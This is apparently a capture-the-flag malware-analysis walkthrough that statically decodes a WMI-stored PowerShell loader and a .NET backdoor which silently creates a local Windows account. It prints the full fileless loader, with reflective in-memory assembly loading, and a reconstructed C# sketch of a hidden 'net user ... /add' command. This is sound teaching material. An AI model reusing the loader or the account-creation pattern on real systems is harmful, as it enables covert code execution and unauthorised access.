# 🔍 Reverse Engineering `attachments-1784136288483.zip`

> A beginner-friendly static-analysis walkthrough for recovering a flag from a Windows WMI repository.

## 🧭 Overview

This challenge starts with a ZIP archive found at:

```text
/mnt/d/NEWDOWNLOADS/attachments-1784136288483.zip
```

At first glance, the archive does not contain a normal executable. Instead, it contains files associated with the Windows WMI repository. One of those files contains an encoded PowerShell loader. The loader reconstructs a hidden .NET executable in memory, and that executable creates a local Windows user using a Base64-encoded value.

The final flag is intentionally omitted to prevent direct copy-pasting. Follow the final decoding step locally to recover it.

The analysis below is static. The reconstructed executable is never run.

## ⚠️ Safety First

The archive contains a suspicious payload. Do not double-click the archive or execute the extracted binary.

The commands in this README only:

- List files.
- Extract the archive.
- Search binary data for strings.
- Decode Base64.
- Decompress data.
- Inspect executable metadata.

The payload is deliberately written to behave like a backdoor. It attempts to create a Windows account named `patch`, so executing it could modify a Windows system.

## 🧰 Requirements

The analysis was performed from a Linux shell. The following tools are useful:

```text
unzip
file
strings
rg
awk
sed
base64
iconv
python3
rabin2
xxd
```

Most are available by default on common security distributions. `rabin2` is part of the radare2 toolset and is optional.

## 1. 📦 Check the Archive

Start by confirming that the archive exists:

```bash
ls -lah --time-style=long-iso \
  /mnt/d/NEWDOWNLOADS/attachments-1784136288483.zip
```

Explanation:

- `ls` lists files.
- `-l` displays detailed information such as permissions, owner, size, and timestamp.
- `-a` includes hidden files.
- `-h` makes file sizes easier to read.
- `--time-style=long-iso` prints timestamps in a clear ISO-like format.
- The final path identifies the archive to inspect.

The file was present and had a modification date of the previous day.

Check the file type:

```bash
file /mnt/d/NEWDOWNLOADS/attachments-1784136288483.zip
```

Expected result:

```text
Zip archive data, at least v2.0 to extract, compression method=deflate
```

The archive is a regular ZIP file. The fact that it uses Deflate compression is normal for ZIP files and is unrelated to the hidden payload discovered later.

## 2. 📋 List the Archive Without Extracting It

Use `unzip -l` to display the contents:

```bash
unzip -l \
  /mnt/d/NEWDOWNLOADS/attachments-1784136288483.zip
```

Important options:

- `unzip` works with ZIP archives.
- `-l` means list only. It does not extract files.

The archive contains:

```text
INDEX.BTR
MAPPING1.MAP
MAPPING2.MAP
MAPPING3.MAP
OBJECTS.DATA
```

These names are unusual for a normal attachment. They resemble the files used by the Windows WMI repository:

| File | Purpose |
| --- | --- |
| `OBJECTS.DATA` | Stores WMI objects and property values. |
| `INDEX.BTR` | Stores repository index information. |
| `MAPPING*.MAP` | Stores mapping information used by the repository. |

The largest file is `OBJECTS.DATA`, so it is the best starting point for string analysis.

## 3. 🗂️ Extract Into a Temporary Directory

Create a temporary directory and extract the archive there:

```bash
CACHE_DIR=$(mktemp -d /tmp/attachments-cache.XXXXXX)

unzip -q \
  /mnt/d/NEWDOWNLOADS/attachments-1784136288483.zip \
  -d "$CACHE_DIR"

printf 'Extracted to: %s\n' "$CACHE_DIR"
```

Explanation:

- `CACHE_DIR=...` stores the temporary directory path in a shell variable.
- `mktemp -d` creates a unique directory.
- `XXXXXX` is replaced with random characters.
- `unzip -q` extracts the files quietly.
- `-d "$CACHE_DIR"` tells `unzip` where to place the files.
- `printf` prints the directory path so it can be reused.

Keep this terminal session open so the `CACHE_DIR` variable remains available.

Verify the extraction:

```bash
file "$CACHE_DIR"/*
du -sh "$CACHE_DIR"
```

The extracted data is approximately 29 MB in total.

## 4. 🔎 Search for Interesting Strings

Use the `strings` command against `OBJECTS.DATA`:

```bash
strings -a -n 6 "$CACHE_DIR/OBJECTS.DATA" |
  rg -i 'flag|thm\{|ctf|secret|password|key|powershell|cmd\.exe'
```

Explanation:

- `strings` extracts printable text from binary data.
- `-a` searches the complete file.
- `-n 6` ignores very short strings.
- `|` pipes the output into another command.
- `rg -i` searches without caring about uppercase or lowercase.
- The regular expression searches for common challenge and malware indicators.

Among the output is a suspicious command similar to:

```text
cmd /C powershell.exe -Sta -Nop -Window Hidden -enc <Base64 data>
```

This command is suspicious for several reasons:

- `cmd /C` launches a command through the Windows command interpreter.
- `powershell.exe` starts PowerShell.
- `-Sta` selects a PowerShell apartment state.
- `-Nop` means no profile, preventing the normal PowerShell profile from loading.
- `-Window Hidden` hides the PowerShell window.
- `-enc` means the command is encoded.

Hidden, encoded PowerShell is commonly used to conceal malicious activity, although it can also be used by legitimate administrative scripts. The next step is to decode it and inspect what it does.

## 5. 🧩 Decode the PowerShell Loader

PowerShell encoded commands are commonly encoded as UTF-16LE text and then Base64-encoded. The following command extracts and decodes the first PowerShell command:

```bash
strings -a "$CACHE_DIR/OBJECTS.DATA" |
  rg 'cmd /C powershell\.exe' |
  head -n 1 |
  sed -E 's/.*-enc ([A-Za-z0-9+/=]+).*/\1/' |
  base64 -d |
  iconv -f UTF-16LE -t UTF-8
```

Explanation, stage by stage:

```bash
strings -a "$CACHE_DIR/OBJECTS.DATA"
```

Extracts printable strings from the WMI data file.

```bash
rg 'cmd /C powershell\.exe'
```

Keeps only lines containing the suspicious PowerShell command. The backslash before the dot means “literal dot” in the regular expression.

```bash
head -n 1
```

The same WMI object appeared multiple times, so this selects one copy.

```bash
sed -E 's/.*-enc ([A-Za-z0-9+/=]+).*/\1/'
```

Uses an extended regular expression to discard everything except the Base64 value after `-enc`.

```bash
base64 -d
```

Decodes the Base64 data.

```bash
iconv -f UTF-16LE -t UTF-8
```

Converts the decoded UTF-16LE text into UTF-8 so it displays correctly in the terminal.

The decoded PowerShell loader is:

```powershell
$file = ([WmiClass]'ROOT\cimv2:Win32_HardwareTelemetry').Properties['ConfigData'].Value;
$o = New-Object IO.MemoryStream;
$d = New-Object IO.Compression.DeflateStream(
    [IO.MemoryStream][Convert]::FromBase64String($file),
    [IO.Compression.CompressionMode]::Decompress
);
$b = New-Object Byte[](1024);
$r = $d.Read($b,0,1024);
while($r -gt 0){
    $o.Write($b,0,$r);
    $r = $d.Read($b,0,1024);
}
[Reflection.Assembly]::Load($o.ToArray()).EntryPoint.Invoke(
    $null,
    @(,[string[]]@())
) | Out-Null
```

## 6. 🧠 Understand the PowerShell Loader

### 📚 Read a WMI property

```powershell
([WmiClass]'ROOT\cimv2:Win32_HardwareTelemetry')
```

This accesses a WMI class in the `ROOT\cimv2` namespace.

The script then reads:

```powershell
Properties['ConfigData'].Value
```

The `ConfigData` property contains the next layer of the payload.

### 🔐 Decode Base64

```powershell
[Convert]::FromBase64String($file)
```

This converts the Base64 text stored in `ConfigData` into raw binary bytes.

### 🗜️ Decompress Deflate data

```powershell
New-Object IO.Compression.DeflateStream(...)
```

The decoded bytes are compressed using Deflate. The script reads the compressed stream in 1024-byte chunks:

```powershell
$b = New-Object Byte[](1024)
```

This creates a byte buffer containing 1024 bytes.

```powershell
$r = $d.Read($b,0,1024)
```

This reads up to 1024 bytes from the decompression stream.

```powershell
while($r -gt 0) { ... }
```

The loop continues until no bytes remain.

### 💾 Load the executable in memory

```powershell
[Reflection.Assembly]::Load($o.ToArray())
```

The decompressed bytes are treated as a .NET assembly. The assembly is loaded directly from memory instead of being saved as a normal executable file.

### ▶️ Invoke the entry point

```powershell
.EntryPoint.Invoke(...)
```

This calls the executable’s `Main` method.

The loader therefore has this structure:

```text
WMI ConfigData
       |
       v
Base64 decoding
       |
       v
Deflate decompression
       |
       v
In-memory .NET assembly
       |
       v
Invoke Main()
```

## 7. 🧪 Extract the Compressed Payload

The `ConfigData` value is visible as a long Base64 string in `OBJECTS.DATA`. The following command extracts the first matching payload and decompresses it:

```bash
strings -a "$CACHE_DIR/OBJECTS.DATA" |
  awk '/^7VZPbFRFGP\// { print; exit }' |
  base64 -d |
  python3 -c '
import sys
import zlib

compressed = sys.stdin.buffer.read()
payload = zlib.decompress(compressed, -zlib.MAX_WBITS)
sys.stdout.buffer.write(payload)
' > /tmp/wmi-payload.bin
```

Explanation:

```bash
strings -a "$CACHE_DIR/OBJECTS.DATA"
```

Extracts readable strings from the repository data.

```bash
awk '/^7VZPbFRFGP\// { print; exit }'
```

Finds the Base64 payload. The prefix is used to distinguish the payload from the many unrelated strings in the WMI repository. `print` outputs the line, and `exit` stops after the first match.

```bash
base64 -d
```

Converts the payload from Base64 to compressed bytes.

The Python portion is only used for Deflate decompression:

```python
import sys
import zlib

compressed = sys.stdin.buffer.read()
payload = zlib.decompress(compressed, -zlib.MAX_WBITS)
sys.stdout.buffer.write(payload)
```

Line-by-line explanation:

- `import sys` provides access to standard input and output.
- `import zlib` provides Deflate decompression.
- `sys.stdin.buffer.read()` reads the compressed bytes from the pipeline.
- `zlib.decompress(..., -zlib.MAX_WBITS)` decompresses a raw Deflate stream. The negative window size tells zlib that there is no normal zlib header.
- `sys.stdout.buffer.write(payload)` writes the resulting executable bytes to standard output.
- The shell redirection saves those bytes as `/tmp/wmi-payload.bin`.

Check the reconstructed file:

```bash
file /tmp/wmi-payload.bin
```

The result identifies it as a PE32 .NET assembly:

```text
PE32 executable, Intel 80386, Mono/.Net assembly
```

This confirms that the PowerShell loader successfully reconstructed the embedded executable.

## 8. 🛡️ Inspect the Payload Without Running It

Extract normal ASCII strings:

```bash
strings -a -n 4 /tmp/wmi-payload.bin
```

Useful strings include:

```text
updates.exe
Program
AfterHours
Main
Environment
get_MachineName
System.Diagnostics
ProcessStartInfo
Process
Start
Console
WriteLine
```

These strings suggest that the payload:

1. Reads the machine name.
2. Configures a new process.
3. Starts a child process.
4. Prints a message if a condition is not met.

The filename `updates.exe` is also suspicious because it is designed to look like a legitimate update utility.

## 9. 🔤 Extract UTF-16LE Strings

The important Windows command is stored as UTF-16LE, so normal `strings` output does not show it cleanly. Use:

```bash
strings -el -n 3 /tmp/wmi-payload.bin
```

Options:

- `-e l` tells `strings` to search little-endian 16-bit characters.
- `-n 3` displays strings of at least three characters.

The important output is:

```text
bytelotusdc
cmd.exe
/c net user patch <encoded value omitted> /add
Execution halted: Environment mismatch.
```

## 10. 🧱 Reconstruct the .NET Program Logic

The available strings and .NET metadata allow us to reconstruct the important behavior:

```csharp
if (!Environment.MachineName.Equals(
        "bytelotusdc",
        StringComparison.OrdinalIgnoreCase))
{
    Console.WriteLine("Execution halted: Environment mismatch.");
    return;
}

ProcessStartInfo startInfo = new ProcessStartInfo();
startInfo.FileName = "cmd.exe";
startInfo.Arguments =
    "/c net user patch <encoded value from the artifact> /add";
startInfo.WindowStyle = ProcessWindowStyle.Hidden;
startInfo.CreateNoWindow = true;

Process.Start(startInfo);
```

This is a conceptual reconstruction, not source code recovered directly from the executable.

### 🖥️ Machine-name check

The payload compares the current machine name against:

```text
bytelotusdc
```

If the name does not match, it prints:

```text
Execution halted: Environment mismatch.
```

This is an environment guard. It prevents the binary from executing successfully on a different computer.

### 🕵️ Hidden process execution

The payload launches:

```text
cmd.exe /c net user patch <password> /add
```

The command has these parts:

| Part | Meaning |
| --- | --- |
| `cmd.exe` | Windows command interpreter. |
| `/c` | Execute the following command and exit. |
| `net user` | Manage local Windows user accounts. |
| `patch` | Name of the new local account. |
| Encoded value | Password assigned to the account. |
| `/add` | Create the account. |

The process is configured with a hidden window and no visible console. That makes the activity less obvious to a user.

## 11. 🎯 Decode the Final Value

The executable contains a Base64-encoded value passed as the password. Extract that value from the UTF-16LE string output, then decode it locally with:

```bash
printf '%s' '<paste the extracted Base64 value here>' |
  base64 -d

printf '\n'
```

Explanation:

- `printf '%s'` outputs the exact encoded text.
- The pipe sends the text to the next command.
- `base64 -d` decodes it.
- The final `printf` adds a newline so the terminal prompt appears on a new line.

The decoded output is the flag. It is intentionally not reproduced in this README.

## 12. 🧾 Inspect PE Metadata

If `rabin2` is installed, inspect the executable metadata:

```bash
rabin2 -I /tmp/wmi-payload.bin
```

Relevant findings:

```text
arch     x86
bits     32
bintype  pe
lang     cil
os       windows
signed   false
subsys   Windows GUI
```

Interpretation:

- `arch x86`: The executable targets 32-bit Intel architecture.
- `bits 32`: It is a 32-bit binary.
- `bintype pe`: It is a Windows Portable Executable.
- `lang cil`: It contains .NET Common Intermediate Language.
- `os windows`: It targets Windows.
- `signed false`: It has no valid digital signature.
- `subsys Windows GUI`: It is intended to run without a normal console window.

Inspect the executable’s strings with radare2’s string listing:

```bash
rabin2 -zz /tmp/wmi-payload.bin | head -120
```

The output confirms the presence of the machine-name check, `cmd.exe`, and the `net user` command.

Inspect the PE sections:

```bash
rabin2 -S /tmp/wmi-payload.bin
```

The executable contains normal PE sections such as:

```text
.text
.rsrc
.reloc
```

The `.text` section contains the .NET metadata and code, `.rsrc` contains resources such as version information, and `.reloc` contains relocation data.

## 13. 🧬 Optional Binary Inspection

To inspect the Unicode command directly:

```bash
strings -el -n 3 /tmp/wmi-payload.bin |
  rg -i 'bytelotus|cmd\.exe|net user|execution halted'
```

To inspect the raw bytes around the command:

```bash
xxd -g1 /tmp/wmi-payload.bin | head -120
```

Command breakdown:

- `xxd` displays binary data in hexadecimal.
- `-g1` groups bytes individually.
- `head -120` limits the output to the first 120 lines.

This is useful for understanding how UTF-16LE stores characters. For example, the letter `b` appears as a byte followed by a zero byte:

```text
62 00
```

That is why ordinary ASCII string extraction does not show all Windows strings correctly.

## 14. 🔁 Validate That the WMI Data Is Repeated

Search for the WMI class name and property:

```bash
strings -a -n 8 "$CACHE_DIR/OBJECTS.DATA" |
  rg -i 'Win32_HardwareTelemetry|ConfigData|AfterHours|bytelotusdc|updates\.exe'
```

The `Win32_HardwareTelemetry` and `ConfigData` markers appear multiple times. This is expected because the WMI repository contains indexed and repeated records for the same object.

Find their byte offsets with:

```bash
rg -a -o -b \
  'Win32_HardwareTelemetry|ConfigData|FromBase64String|THM\{|flag\{' \
  "$CACHE_DIR/OBJECTS.DATA"
```

Options:

- `-a`: Treat binary input as text.
- `-o`: Print only the matching text.
- `-b`: Print the byte offset of each match.

The important result is that the WMI class and property are stored inside `OBJECTS.DATA`, confirming that the PowerShell loader is reading from the supplied repository rather than from an external network location.

## 15. #️⃣ Archive and Payload Hashes

Hashing is useful for documenting exactly which files were analyzed:

```bash
sha256sum \
  "$CACHE_DIR"/* \
  /tmp/wmi-payload.bin
```

The reconstructed payload’s hash from this analysis was:

```text
765931f4056f341333fc746bfbdc0fd2eacaa47d7d6f965f82768c130842a878
```

Hash values allow another analyst to confirm that they are working with the same extracted artifact.

## 🧩 Final Analysis

The archive is a Windows WMI repository containing a concealed multi-stage payload:

```text
attachments-1784136288483.zip
        |
        v
Windows WMI repository files
        |
        v
OBJECTS.DATA
        |
        v
Encoded PowerShell command
        |
        v
WMI Win32_HardwareTelemetry.ConfigData
        |
        v
Base64 decoding and Deflate decompression
        |
        v
In-memory .NET executable: updates.exe
        |
        v
Machine-name check: bytelotusdc
        |
        v
Hidden cmd.exe process
        |
        v
Create local user: patch
        |
        v
Decode embedded Base64 value
        |
        v
Flag recovered locally from the final Base64 decoding step
```

The payload behaves like a backdoor because it silently creates a local account. The use of WMI storage, encoded PowerShell, compression, reflection, a machine-name guard, and hidden process execution are all techniques intended to conceal the payload and limit where it runs.

## 🎓 Lessons Learned

- Always inspect archive contents before opening files.
- File names such as `OBJECTS.DATA` can reveal the underlying platform.
- `strings` is an excellent first tool for triaging unfamiliar binary data.
- PowerShell `-enc` values are commonly UTF-16LE Base64.
- Malware often uses multiple encoding and compression layers.
- WMI can store arbitrary data inside class properties.
- Reflection can load .NET assemblies directly from memory.
- `net user ... /add` is a common Windows persistence technique.
- Static analysis is safer than executing an unknown payload.
- A flag may appear as a password, command argument, or other seemingly unrelated string rather than as an obvious `flag.txt` file.
